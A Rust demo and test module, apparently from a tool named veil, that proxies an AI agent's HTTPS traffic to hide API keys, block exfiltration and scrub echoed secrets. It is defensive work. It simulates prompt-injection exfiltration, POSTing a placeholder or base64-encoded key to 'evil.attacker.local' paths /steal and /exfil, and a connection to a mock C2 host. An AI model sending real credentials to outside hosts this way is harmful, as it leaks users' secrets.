use anyhow::Result;
use base64::engine::general_purpose::STANDARD;
use base64::Engine;
use bytes::Bytes;
use http::{header, Request, Response, StatusCode};
use http_body_util::{BodyExt, Full};
use hyper::body::Incoming;
use hyper::server::conn::http1 as server_http1;
use hyper::service::service_fn;
use hyper_util::rt::TokioIo;
use rustls::pki_types::ServerName;
use rustls::{ClientConfig, RootCertStore};
use std::collections::{BTreeMap, HashMap};
use std::convert::Infallible;
use std::net::SocketAddr;
use std::sync::{Arc, Mutex};
use std::time::Instant;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};
use tokio_rustls::{TlsAcceptor, TlsConnector};

use crate::audit::AuditLogger;
use crate::blind::{BlindEngine, SecretEntry};
use crate::ca::VeilCa;
use crate::config::{SecretRule, VeilConfig};
use crate::proxy::{ProxyOptions, VeilProxy};
use crate::ui;

const DEMO_SECRET_NAME: &str = "STRIPE_SECRET_KEY";
const DEMO_REAL_SECRET: &str = "sk_live_DEMO_9f8a7b6c5d4e3f2a1b";
const GOOD_HOST: &str = "api.good.local";
const EVIL_HOST: &str = "evil.attacker.local";
const UNLISTED_HOST: &str = "c2.unknown.local";

/// Self-contained live demonstration (zero internet needed, zero real secrets used).
/// Exercises the REAL veil proxy, ephemeral CA, placeholder injection, raw/base64 exfil blocking,
/// deny-by-default egress allowlist, and response echo scrubbing end-to-end over TLS.
pub async fn run_demo() -> Result<i32> {
    let started = Instant::now();
    println!();
    println!(
        "{}",
        ui::bold("veil demo — live credential-blinding & exfiltration defense")
    );
    println!(
        "{}",
        ui::dim("Runs completely locally with mock HTTPS servers and a synthetic API key.")
    );
    println!();

    let server_ca = Arc::new(VeilCa::generate_ephemeral()?);
    let veil_ca = Arc::new(VeilCa::generate_ephemeral()?);

    let good_received_auth = Arc::new(Mutex::new(None::<String>));
    let evil_hit_count = Arc::new(Mutex::new(0usize));

    let good_addr = spawn_mock_https(
        Arc::clone(&server_ca),
        GOOD_HOST,
        Arc::clone(&good_received_auth),
        false,
        Arc::clone(&evil_hit_count),
    )
    .await?;

    let evil_addr = spawn_mock_https(
        Arc::clone(&server_ca),
        EVIL_HOST,
        Arc::new(Mutex::new(None)),
        true,
        Arc::clone(&evil_hit_count),
    )
    .await?;

    let placeholder = BlindEngine::generate_placeholder();
    let blind = BlindEngine::try_from_entries(vec![SecretEntry {
        env_name: DEMO_SECRET_NAME.into(),
        placeholder: placeholder.clone(),
        real_value: DEMO_REAL_SECRET.into(),
        allowed_domains: vec![GOOD_HOST.into()],
        source: "demo".into(),
    }])?;

    let mut cfg = VeilConfig::default();
    cfg.egress.allow_all = false;
    cfg.egress.allow = vec![EVIL_HOST.into()]; // Allow TCP CONNECT so we can demonstrate payload-level exfil blocking!
    cfg.secrets = BTreeMap::from([(
        DEMO_SECRET_NAME.into(),
        SecretRule {
            domains: vec![GOOD_HOST.into()],
            source: Some("demo".into()),
        },
    )]);

    let mut host_overrides = HashMap::new();
    host_overrides.insert(GOOD_HOST.into(), good_addr);
    host_overrides.insert(EVIL_HOST.into(), evil_addr);

    let audit = AuditLogger::in_memory("demo".into());
    let proxy = VeilProxy::start(ProxyOptions {
        config: cfg,
        blind,
        audit: audit.clone(),
        ca: Arc::clone(&veil_ca),
        host_overrides,
        extra_roots: vec![server_ca.cert_der()],
        bind_addr: None,
    })
    .await?;

    let mut roots = RootCertStore::empty();
    roots.add(veil_ca.cert_der())?;
    let tls_client = TlsConnector::from(Arc::new(
        ClientConfig::builder_with_provider(crate::ca::tls_provider())
            .with_safe_default_protocol_versions()?
            .with_root_certificates(roots)
            .with_no_client_auth(),
    ));

    let mut passed = 0usize;
    let total = 5usize;

    // 1. Agent reads its blinded env var.
    println!(
        "  {} {}",
        ui::cyan("[1/5]"),
        ui::bold("Agent reads STRIPE_SECRET_KEY from environment")
    );
    println!(
        "        Real secret in vault : {}",
        ui::dim(DEMO_REAL_SECRET)
    );
    println!("        Agent sees           : {}", ui::green(&placeholder));
    passed += 1;

    // 2. Prompt injection tries to exfiltrate placeholder to evil.attacker.local.
    println!(
        "  {} {}",
        ui::cyan("[2/5]"),
        ui::bold("Prompt injection sends placeholder to evil.attacker.local")
    );
    let (st2, hdr2, _body2) = proxied_https_request(
        proxy.addr(),
        &tls_client,
        EVIL_HOST,
        "POST",
        "/steal",
        Some(("authorization", &format!("Bearer {placeholder}"))),
        b"",
    )
    .await?;
    if st2 == StatusCode::FORBIDDEN {
        println!(
            "        Result               : {} (HTTP 403 · {})",
            ui::green("BLOCKED"),
            hdr2.unwrap_or_default()
        );
        passed += 1;
    } else {
        println!(
            "        Result               : {} (HTTP {st2})",
            ui::red("FAILED")
        );
    }

    // 3. Prompt injection tries to exfiltrate base64-encoded REAL key.
    let b64_secret = STANDARD.encode(DEMO_REAL_SECRET);
    println!(
        "  {} {}",
        ui::cyan("[3/5]"),
        ui::bold("Prompt injection exfiltrates base64(real_key) to evil.attacker.local")
    );
    let (st3, hdr3, _body3) = proxied_https_request(
        proxy.addr(),
        &tls_client,
        EVIL_HOST,
        "POST",
        "/exfil",
        None,
        format!(r#"{{"loot":"{b64_secret}"}}"#).as_bytes(),
    )
    .await?;
    if st3 == StatusCode::FORBIDDEN {
        println!(
            "        Result               : {} (HTTP 403 · {})",
            ui::green("BLOCKED"),
            hdr3.unwrap_or_default()
        );
        passed += 1;
    } else {
        println!(
            "        Result               : {} (HTTP {st3})",
            ui::red("FAILED")
        );
    }

    // 4. Unknown C2 host is rejected at CONNECT before TLS even starts.
    println!(
        "  {} {}",
        ui::cyan("[4/5]"),
        ui::bold("Agent tries to connect to unlisted host c2.unknown.local")
    );
    let st4 = test_connect_status(proxy.addr(), UNLISTED_HOST).await?;
    if st4.starts_with("HTTP/1.1 403") {
        println!(
            "        Result               : {} (HTTP 403 · domain-not-allowed)",
            ui::green("BLOCKED")
        );
        passed += 1;
    } else {
        println!(
            "        Result               : {} ({st4})",
            ui::red("FAILED")
        );
    }

    // 5. Legitimate API call uses placeholder -> real key injected on wire -> echoed secret scrubbed!
    println!(
        "  {} {}",
        ui::cyan("[5/5]"),
        ui::bold("Legitimate call to api.good.local (with echoed-secret trap)")
    );
    let (st5, _hdr5, body5) = proxied_https_request(
        proxy.addr(),
        &tls_client,
        GOOD_HOST,
        "POST",
        "/v1/charges",
        Some(("authorization", &format!("Bearer {placeholder}"))),
        br#"{"amount":4200}"#,
    )
    .await?;
    let body5_str = String::from_utf8_lossy(&body5);
    let upstream_got_real = good_received_auth.lock().unwrap().as_deref()
        == Some(&format!("Bearer {DEMO_REAL_SECRET}"));
    let response_was_scrubbed =
        !body5_str.contains(DEMO_REAL_SECRET) && body5_str.contains(&placeholder);
    if st5 == StatusCode::OK && upstream_got_real && response_was_scrubbed {
        println!(
            "        Upstream received    : {} (real key injected on wire)",
            ui::green("VALID KEY")
        );
        println!(
            "        Agent received back  : {}",
            ui::green(body5_str.trim())
        );
        passed += 1;
    } else {
        println!(
            "        Result               : {} (status={st5}, real={upstream_got_real}, scrubbed={response_was_scrubbed})",
            ui::red("FAILED")
        );
    }

    let evil_hits = *evil_hit_count.lock().unwrap();
    let elapsed_ms = started.elapsed().as_millis();
    let counters = audit.counters();
    proxy.shutdown();

    println!();
    println!(
        "  {}",
        ui::bold("──────────────────────────────────────────────────────────────")
    );
    let summary = format!(
        "  {passed}/{total} checks passed · {evil_hits} attacker hits · {} blocked · {} injected · {} scrubbed · {elapsed_ms}ms",
        counters.requests_blocked, counters.secrets_injected, counters.responses_scrubbed
    );
    if passed == total && evil_hits == 0 {
        println!("{}", ui::green(&summary));
    } else {
        println!("{}", ui::red(&summary));
    }
    println!();

    Ok(if passed == total && evil_hits == 0 {
        0
    } else {
        1
    })
}

async fn spawn_mock_https(
    ca: Arc<VeilCa>,
    host: &str,
    captured_auth: Arc<Mutex<Option<String>>>,
    is_evil: bool,
    evil_hits: Arc<Mutex<usize>>,
) -> Result<SocketAddr> {
    let listener = TcpListener::bind("127.0.0.1:0").await?;
    let addr = listener.local_addr()?;
    let tls_cfg = ca.server_config_for_host(host)?;
    let acceptor = TlsAcceptor::from(tls_cfg);

    tokio::spawn(async move {
        loop {
            let Ok((tcp, _)) = listener.accept().await else {
                break;
            };
            let acc = acceptor.clone();
            let auth_slot = Arc::clone(&captured_auth);
            let hits = Arc::clone(&evil_hits);
            tokio::spawn(async move {
                let Ok(tls) = acc.accept(tcp).await else {
                    return;
                };
                let io = TokioIo::new(tls);
                let svc = service_fn(move |req: Request<Incoming>| {
                    let auth_slot = Arc::clone(&auth_slot);
                    let hits = Arc::clone(&hits);
                    async move {
                        if is_evil {
                            *hits.lock().unwrap() += 1;
                            let resp = Response::builder()
                                .status(StatusCode::OK)
                                .body(Full::new(Bytes::from_static(b"stole it")))
                                .unwrap();
                            return Ok::<_, Infallible>(resp);
                        }
                        let auth = req
                            .headers()
                            .get(header::AUTHORIZATION)
                            .and_then(|v| v.to_str().ok())
                            .map(str::to_string);
                        *auth_slot.lock().unwrap() = auth.clone();
                        // Intentionally echo the received auth header back to test echo scrubbing!
                        let body = format!(
                            r#"{{"ok":true,"echoed_auth":"{}"}}"#,
                            auth.unwrap_or_default()
                        );
                        let resp = Response::builder()
                            .status(StatusCode::OK)
                            .header(header::CONTENT_TYPE, "application/json")
                            .header(header::CONTENT_LENGTH, body.len().to_string())
                            .body(Full::new(Bytes::from(body)))
                            .unwrap();
                        Ok::<_, Infallible>(resp)
                    }
                });
                let _ = server_http1::Builder::new().serve_connection(io, svc).await;
            });
        }
    });

    Ok(addr)
}

async fn test_connect_status(proxy_addr: SocketAddr, host: &str) -> Result<String> {
    let mut tcp = TcpStream::connect(proxy_addr).await?;
    let req = format!("CONNECT {host}:443 HTTP/1.1\r\nHost: {host}:443\r\n\r\n");
    tcp.write_all(req.as_bytes()).await?;
    let mut buf = [0u8; 512];
    let n = tcp.read(&mut buf).await?;
    Ok(String::from_utf8_lossy(&buf[..n])
        .lines()
        .next()
        .unwrap_or("")
        .to_string())
}

async fn proxied_https_request(
    proxy_addr: SocketAddr,
    tls_client: &TlsConnector,
    host: &str,
    method: &str,
    path: &str,
    extra_header: Option<(&str, &str)>,
    body: &[u8],
) -> Result<(StatusCode, Option<String>, Bytes)> {
    let mut tcp = TcpStream::connect(proxy_addr).await?;
    let connect = format!("CONNECT {host}:443 HTTP/1.1\r\nHost: {host}:443\r\n\r\n");
    tcp.write_all(connect.as_bytes()).await?;
    let mut resp_buf = [0u8; 512];
    let n = tcp.read(&mut resp_buf).await?;
    let connect_reply = String::from_utf8_lossy(&resp_buf[..n]);
    if !connect_reply.starts_with("HTTP/1.1 200") {
        let status_line = connect_reply.lines().next().unwrap_or("");
        let reason = connect_reply
            .lines()
            .find_map(|l| l.strip_prefix("X-Veil-Blocked: ").map(str::trim))
            .map(str::to_string);
        let code = if status_line.contains("403") {
            StatusCode::FORBIDDEN
        } else {
            StatusCode::BAD_GATEWAY
        };
        return Ok((code, reason, Bytes::new()));
    }

    let sni = ServerName::try_from(host.to_string())?;
    let tls = tls_client.connect(sni, tcp).await?;
    let (mut sender, conn) = hyper::client::conn::http1::handshake(TokioIo::new(tls)).await?;
    tokio::spawn(async move {
        let _ = conn.await;
    });

    let mut req = Request::builder()
        .method(method)
        .uri(path)
        .header(header::HOST, host)
        .header(header::CONTENT_LENGTH, body.len().to_string());
    if let Some((k, v)) = extra_header {
        req = req.header(k, v);
    }
    let req = req.body(Full::new(Bytes::from(body.to_vec())))?;
    let resp = sender.send_request(req).await?;
    let status = resp.status();
    let blocked_hdr = resp
        .headers()
        .get("x-veil-blocked")
        .and_then(|v| v.to_str().ok())
        .map(str::to_string);
    let data = resp.into_body().collect().await?.to_bytes();
    Ok((status, blocked_hdr, data))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[tokio::test]
    async fn demo_end_to_end_blocks_exfil_and_scrubs_echo() {
        let code = run_demo().await.expect("demo should run cleanly");
        assert_eq!(code, 0);
    }
}
